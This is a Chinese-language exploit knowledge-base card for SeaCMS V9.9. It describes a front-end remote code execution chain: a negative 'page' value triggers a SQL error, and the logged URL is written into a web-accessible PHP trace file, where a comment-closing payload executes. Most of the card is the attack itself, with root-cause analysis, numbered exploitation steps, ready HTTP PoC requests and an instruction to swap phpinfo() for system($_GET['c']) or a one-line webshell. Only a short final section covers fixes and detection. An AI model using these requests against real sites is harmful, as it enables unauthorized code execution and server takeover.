---
id: web-php-rce-seacms-comment-page-negative-limit-error-trace-url-breakout
title: SeaCMS 前台 comment/api 负数 page 引发 limit 语法错误：报错日志 mysqli_error_trace.php 的 Page URL 行注入 payload=*/phpinfo();/* 注释闭合 RCE
type: scenario
domain: web
path: web/php/rce
technique: seacms-comment-page-negative-limit-error-trace-url-breakout
tags:
- php
- seacms
- cms
- sqli
- error-based
- file-write
- comment-breakout
- rce
- front-end
- is-numeric-bypass
cve: []
severity: high
confidence: high
status: verified
affected_versions: SeaCMS V9.9（原文称某cms V9.9）
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1287
  verified_at: '2026-12-15T05:18:01+08:00'
  notes: 已对照原文及 25 张图核对：comment/api/index.php is_numeric 放行负数 page（图19）、ReadData/Readmlist 第88行 limit ($page-1)*$size（图20-22）、limit -20,10 报错（图23）、mysqli_error_trace.php 的 Page URL 行被写入 payload=*/phpinfo();/*（图24/25）均与原文一致。与既有 rlist 变量覆盖卡（Readrlist id in($ids) 注入 + *hex/ 过滤器拼闭合符）触发参数、注入点、闭合机制均不同，仅同一落点，并列保留理由成立且两卡已互链；affected_versions 初稿 SeaCMS V9.9 与原文一致未改动；无来源字段，路径合法。未验证点：PoC 未复跑。
url: /docs/web/php/rce/web-php-rce-seacms-comment-page-negative-limit-error-trace-url-breakout/
draft: false
kb_aliases:
- SeaCMS page=-1 报错写入
- mysqli_error_trace.php Page 行注入
- comment/api/index.php limit -20,10
- 负数 page 报错日志 getshell
- 注释闭合 phpinfo
- 海洋CMS 前台 getshell
---

## 一句话结论

SeaCMS V9.9 前台 `comment/api/index.php` 用 `is_numeric` 校验 `page` 但放行负数：`page=-1` 代入 `Readmlist` 的 `limit ".($page-1)*$size.",$size"` 得 `limit -20,10` 触发 MySQL 语法错误；`DisplayError` 把错误与请求 URL 追加写入 Web 可访问的 `data/mysqli_error_trace.php`（格式 `<?php /* Page: <URL> ... */ ?>`），查询串中的 `payload=*/phpinfo();/*` 原样落盘即可闭合注释、注入 PHP 代码，访问该 trace 文件即 RCE。与既有 `rlist` 变量覆盖注入卡是同一落点的另一条注入路径：不需要控制 `$rlist`，也不需要 `*hex/` 过滤器拼接闭合符。

## 原理

- **负数通过 is_numeric**：入口 `comment/api/index.php` 中 `$id = (isset($gid)&&is_numeric($gid)) ? $gid : 0; $page = (isset($page)&&is_numeric($page)) ? $page : 1;`——`is_numeric('-1')` 为 true，仅限制“是数字”而不限制正整型。
- **报错 SQL**：`$h = ReadData($id,$page);` → ReadData 里 `$ret = array("","",$page,0,10,$type,$id); if($id>0) $ret[0] = Readmlist($id,$page,$ret[4]);` → Readmlist 拼 `$sql = "SELECT ... FROM sea_comment WHERE m_type=$type AND v_id=$id ORDER BY id DESC limit ".($page-1)*$size.",$size";`。`page=-1`、`size=10` 时为 `limit -20,10`，MySQL 报 Error 1064 near '-20,10'。Readmlist 开头的 `str_ireplace` 黑名单只清洗全局 `$rlist`，对数字表达式 `$page` 不起作用。
- **报错落盘**：查询失败走 `DisplayError`，把 `Page: <请求 URI>` 与 `Error: <mysqli_error> <br />Error sql: <font color='red'>SQL</font>` 追加写入 `data/mysqli_error_trace.php`，整体包在 `<?php /* ... */ ?>` 注释里（原文截图）。
- **注释闭合**：请求 URI 原样带查询串写入 `Page: ...` 行；带 `&payload=*/phpinfo();/*` 时该行变为 `Page: /seacms/comment/api/index.php?page=-1&gid=666&payload=*/phpinfo();/*` → `*/` 结束开头的 `/*` 注释，`phpinfo();` 成为可执行 PHP，随后的 `/*` 重新进入注释，文件末尾原有的 `*/ ?>` 负责收尾。
- **为什么成立**：`is_numeric` 不等于正整数，负数进入 LIMIT 制造可控报错；错误日志落在 Web 目录的 `.php` 文件内，且 URL 内容未做任何转义或过滤，攻击者可用一个普通参数夹带闭合符。

## 触发条件

- SeaCMS V9.9；`/comment/api/index.php` 可未授权访问（前台评论接口）。
- `data/` 目录可写，`data/mysqli_error_trace.php` 可通过 HTTP 访问（默认报错落盘行为）。
- MySQL 对 `limit -20,10` 报语法错误（默认即报 Error 1064）。
- Web 服务器把 `.php` 当 PHP 解析（trace 文件后缀即 `.php`）。

## 利用步骤

1. 请求 `comment/api/index.php?page=-1&gid=666`，页面回显 SQL 语法错误（near '-20,10'）。
2. 请求 `data/mysqli_error_trace.php`，确认文件出现 `<?php /* Page: ... Error: ... */ ?>` 结构。
3. 带上夹带参数重新请求：`comment/api/index.php?page=-1&gid=666&payload=*/phpinfo();/*`，trace 的 Page 行被写入 `...&payload=*/phpinfo();/*`。
4. 访问 `data/mysqli_error_trace.php`，`phpinfo()` 执行。
5. 把 `phpinfo();` 换成 `system($_GET['c']);` 或一句话木马即 getshell；trace 文件会追加多条记录，payload 需能容忍前后注释结构（`/*` 收尾）。
6. 修复验证：page 强制正整数、错误日志移出 Web 目录后 payload 失效。

## PoC

```http
GET /seacms/comment/api/index.php?page=-1&gid=666 HTTP/1.1
Host: target
```

```http
GET /seacms/comment/api/index.php?page=-1&gid=666&payload=*/phpinfo();/* HTTP/1.1
Host: target
```

```http
GET /seacms/data/mysqli_error_trace.php HTTP/1.1
Host: target
```

写入的 trace 片段（原文截图）：

```text
<?php /*
Page: /seacms/comment/api/index.php?page=-1&gid=666&payload=*/phpinfo();/*
Error: You have an error in your SQL syntax; ... near '-20,10' at line 1 <br />Error sql: <font color='red'>SELECT id,uid,username,dtime,reply,msg,agree,anti,pic,vote,ischeck FROM sea_comment WHERE m_type=1 AND v_id=666 ORDER BY id DESC limit -20,10 </font>
*/ ?>
```

## 变体与关联

- 同一落点另一种注入路径：[[web-php-rce-seacms-comment-rlist-sql-error-trace-comment-breakout]]（`rlist[]` 变量覆盖 → `id in ($ids)` SQL 注入 → SQL 片段进 trace，并用 `*hex/` 让过滤器拼出 `*/`；其 affected_versions 为 SeaCMS <= 9.92）。本卡用负数 `page` 在 LIMIT 子句报错，由 `Page:` URL 行夹带闭合符，不需要变量覆盖与 `*hex/` 绕过。
- 入口机制关联：[[web-php-seacms-variable-override-session-admin-hashstr-getshell]]（同 CMS 伪全局变量/变量覆盖）。
- 同篇其余漏洞：[[web-generic-sqli-seacms-v99-admin-unquoted-concat-leftselect-eid]]、[[web-php-rce-seacms-admin-config-edit-key-name-config-write]]。
- 边界：`data/` 不可写、trace 文件被删除或禁止访问时失效；若 `page` 被强制为正整数则无法制造该 SQL 报错。

## 检测与防御

- 修复：`$page = max(1, intval($page))`；LIMIT 用整型拼接/参数化；错误日志写到 Web 根目录之外并改 `.log` 后缀，内容做 HTML/转义处理；生产关闭 `display_errors`。
- 检测：`data/mysqli_error_trace.php` 内容增长或出现 `phpinfo`、`system`、`eval`、`assert` 等字样；`comment/api/index.php` 请求 `page` 为负、查询串带 `*/` 或 `payload=`；监控该 trace 文件的 HTTP 访问。
- 防御：WAF 拦截查询串中的 `*/`、`payload=`、负参数；Web 规则禁止访问 `data/` 下缓存/日志文件；升级 SeaCMS 修复版本。
